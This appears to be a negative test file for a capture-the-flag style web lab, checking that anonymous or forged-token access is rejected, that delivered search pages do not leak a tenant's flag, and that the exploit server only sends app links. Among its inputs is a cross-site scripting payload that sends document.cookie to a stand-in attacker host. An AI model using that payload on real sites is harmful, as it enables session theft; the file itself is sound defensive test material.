import { assert, type Ctx } from '../../cli/harness.ts';
const APP = 'https://app.northwind.example';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  for (const q of [
    'printer',
    '<script>fetch(`https://exploit.attacker.example/c?`+document.cookie)</script>',
    '<b>x</b>',
  ])
    clean(await deliver(c, '', APP + '/search?q=' + encodeURIComponent(q)), 'payload ' + q);
  clean(await deliver(c, '', APP + '/'), 'plain visit');
  assert(
    (await c.post('/exploit-server/deliver', { url: 'https://elsewhere.example/' })).status === 400,
    'only app links are sent',
  );
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
